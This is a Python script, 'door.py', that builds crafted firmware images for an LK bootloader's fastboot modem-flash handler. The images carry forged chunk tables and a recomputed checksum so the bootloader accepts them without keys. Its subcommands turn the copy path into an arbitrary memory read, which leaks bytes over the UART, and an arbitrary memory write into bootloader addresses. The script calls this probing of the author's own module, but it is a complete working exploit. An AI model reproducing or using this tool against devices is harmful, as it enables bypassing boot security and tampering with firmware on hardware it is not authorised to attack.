#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""door.py -- test-image generator for the keyless IM*H copy path in LK (own lab).

Builds plaintext IM*H v2 containers with arbitrary chunk table entries
(rel / len / addr) and a small payload, for probing how the LK fastboot
`flash:modem-sparrow-*` handler uses the chunk table on our own module.

Calibrated on the module (fault oracle 2026-12-27, LK P4DKF_LOCAL):
    image buffer base = 0x61128000 (fastboot download buffer)
    payload base      = image_base + 0xC0 + 0x20*N + 0x180
    copy source       = payload_base + chunk.rel        (r11 = payload base)
    copy dest         = chunk.address                   (keyid 0x214, bit 4)
    encr_cksum (+0x6C) = -(sum32(header+table with +0x6C=0) + sum32(payload))
    the LK verifies encr_cksum even when there are no keys ("checksum verify failed")

Subcommands
  read --addr T --len N --out-prefix P      1-byte chunks from LK address T -> dst (UART THR)
  payload-read --payload HEX --out OUT.img  32 chunks reading payload[0..31] (self-test)
  write --addr T --data HEX --out OUT.img   4-byte words from payload -> LK address T
--img-base / --extra allow calibrating shifts.
Run: python3 -I door.py ...
"""
import argparse
import hashlib
import struct
import sys

HDR_BASE = 0xC0
ENTRY = 0x20
SIG = 0x180
MAX_CHUNKS = 32
UART_THR = 0x48020000
IMG_BASE = 0x61128000


def align_up(x, a=32):
    return (x + a - 1) // a * a


def sum32(buf):
    r = len(buf) & 3
    if r:
        buf = buf + b"\x00" * (4 - r)
    return sum(struct.unpack("<%dI" % (len(buf) // 4), buf)) & 0xFFFFFFFF


def word_sum_le_u32(buf):
    return sum32(bytes(buf))


def build(name, chunks, payload, product=0xB10000, format_flags=0x01000000,
          scb=0x00000003, auth=b"PRAK", enc=b"TBIE", entry=None,
          aux=b"TBLD", aux_date=0x20260413):
    """chunks: list of dicts(tag, rel, len, addr, flags=0)."""
    n = len(chunks)
    if not (1 <= n <= MAX_CHUNKS):
        raise SystemExit(f"chunk count {n} out of range 1..{MAX_CHUNKS}")
    hs = HDR_BASE + ENTRY * n
    payload = bytes(payload)
    ps = align_up(len(payload))
    payload = payload + b"\x00" * (ps - len(payload))
    total = hs + SIG + ps
    hdr = bytearray(hs)
    hdr[0:4] = b"IM*H"
    struct.pack_into("<I", hdr, 0x04, 2)
    struct.pack_into("<I", hdr, 0x08, total)
    struct.pack_into("<I", hdr, 0x0C, product)
    struct.pack_into("<I", hdr, 0x10, hs)
    struct.pack_into("<I", hdr, 0x14, SIG)
    struct.pack_into("<I", hdr, 0x18, ps)
    struct.pack_into("<I", hdr, 0x1C, total)
    struct.pack_into("<I", hdr, 0x20, format_flags)
    struct.pack_into("<I", hdr, 0x24, scb)
    hdr[0x28:0x2C] = auth
    hdr[0x2C:0x30] = enc
    nm = name.encode("latin1")[:32]
    hdr[0x40:0x40 + len(nm)] = nm
    hdr[0x60:0x64] = aux.ljust(4, b"\x00")[:4]
    struct.pack_into("<I", hdr, 0x64, 0)
    struct.pack_into("<I", hdr, 0x68, aux_date)
    if entry is None:
        entry = chunks[0]["addr"]
    struct.pack_into("<Q", hdr, 0x90, entry)
    struct.pack_into("<I", hdr, 0x98, word_sum_le_u32(payload))
    struct.pack_into("<I", hdr, 0x9C, n)
    hdr[0xA0:0xC0] = hashlib.sha256(payload).digest()
    for i, c in enumerate(chunks):
        b = HDR_BASE + i * ENTRY
        tag = c.get("tag", b"BLLK")
        if isinstance(tag, str):
            tag = tag.encode("latin1")
        hdr[b:b + 4] = tag.ljust(4, b"\x00")[:4]
        struct.pack_into("<III", hdr, b + 4, c["rel"] & 0xFFFFFFFF, c["len"], c.get("flags", 0))
        struct.pack_into("<Q", hdr, b + 16, c["addr"])
        struct.pack_into("<Q", hdr, b + 24, 0)
    encr = (-(sum32(bytes(hdr)) + sum32(payload))) & 0xFFFFFFFF
    struct.pack_into("<I", hdr, 0x6C, encr)
    return bytes(hdr) + b"\x00" * SIG + payload


def hssig(n):
    return HDR_BASE + ENTRY * n + SIG


def cmd_read(a):
    n = a.len
    k = 0
    for start in range(0, n, MAX_CHUNKS):
        count = min(MAX_CHUNKS, n - start)
        hs = hssig(count)
        chunks = []
        for i in range(count):
            t = a.addr + start + i
            rel = (t - a.img_base - hs - a.extra) & 0xFFFFFFFF
            chunks.append(dict(rel=rel, len=1, addr=a.dst))
        img = build(a.name, chunks, b"\x00" * align_up(count), entry=a.entry)
        path = f"{a.out_prefix}{k}.img"
        open(path, "wb").write(img)
        print(f"wrote {path}: {len(img)} B, {count} chunk(s), rel[0]=0x{chunks[0]['rel']:x}")
        k += 1
    print(f"read: {n} byte(s) at 0x{a.addr:x} -> {k} image(s), dst=0x{a.dst:x}, "
          f"img_base=0x{a.img_base:x} extra=0x{a.extra:x}")


def cmd_payload_read(a):
    payload = bytes.fromhex(a.payload)
    count = len(payload)
    if not (1 <= count <= MAX_CHUNKS):
        raise SystemExit("payload length 1..32 bytes")
    pp = payload + b"\x00" * (align_up(count) - count)
    chunks = [dict(rel=(i - a.extra) & 0xFFFFFFFF, len=1, addr=a.dst) for i in range(count)]
    img = build(a.name, chunks, pp, entry=a.entry)
    open(a.out, "wb").write(img)
    print(f"wrote {a.out}: {len(img)} B, {count} chunks, hs+sig=0x{hssig(count):x}, "
          f"rel[0]=0x{chunks[0]['rel']:x} rel[{count-1}]=0x{chunks[-1]['rel']:x}")


def cmd_write(a):
    data = bytes.fromhex(a.data.replace(" ", ""))
    cl = a.chunk_len
    if cl < 1 or len(data) % cl or not (cl <= len(data) <= cl * MAX_CHUNKS):
        raise SystemExit(f"data length {len(data)} must be 1..32 chunks of --chunk-len {cl}")
    n = len(data) // cl
    chunks = [dict(rel=(cl * i - a.extra) & 0xFFFFFFFF, len=cl, addr=a.addr + cl * i) for i in range(n)]
    img = build(a.name, chunks, data, entry=a.entry)
    open(a.out, "wb").write(img)
    print(f"wrote {a.out}: {len(img)} B, {n} chunk(s) of {cl} B, rel[0]=0x{chunks[0]['rel']:x}")


def common(p):
    p.add_argument("--img-base", type=lambda s: int(s, 0), default=IMG_BASE)
    p.add_argument("--extra", type=lambda s: int(s, 0), default=0)
    p.add_argument("--name", default="dsp")
    p.add_argument("--entry", type=lambda s: int(s, 0), default=None)


def main():
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    sub = ap.add_subparsers(dest="cmd", required=True)
    p = sub.add_parser("read"); common(p)
    p.add_argument("--addr", type=lambda s: int(s, 0), required=True)
    p.add_argument("--len", type=int, required=True)
    p.add_argument("--dst", type=lambda s: int(s, 0), default=UART_THR)
    p.add_argument("--out-prefix", required=True)
    p.set_defaults(f=cmd_read)
    p = sub.add_parser("payload-read"); common(p)
    p.add_argument("--payload", default="41" + "00" * 31)
    p.add_argument("--dst", type=lambda s: int(s, 0), default=UART_THR)
    p.add_argument("--out", required=True)
    p.set_defaults(f=cmd_payload_read)
    p = sub.add_parser("write"); common(p)
    p.add_argument("--addr", type=lambda s: int(s, 0), required=True)
    p.add_argument("--data", required=True)
    p.add_argument("--out", required=True)
    p.add_argument("--chunk-len", type=int, default=4)
    p.set_defaults(f=cmd_write)
    a = ap.parse_args()
    a.f(a)


if __name__ == "__main__":
    main()
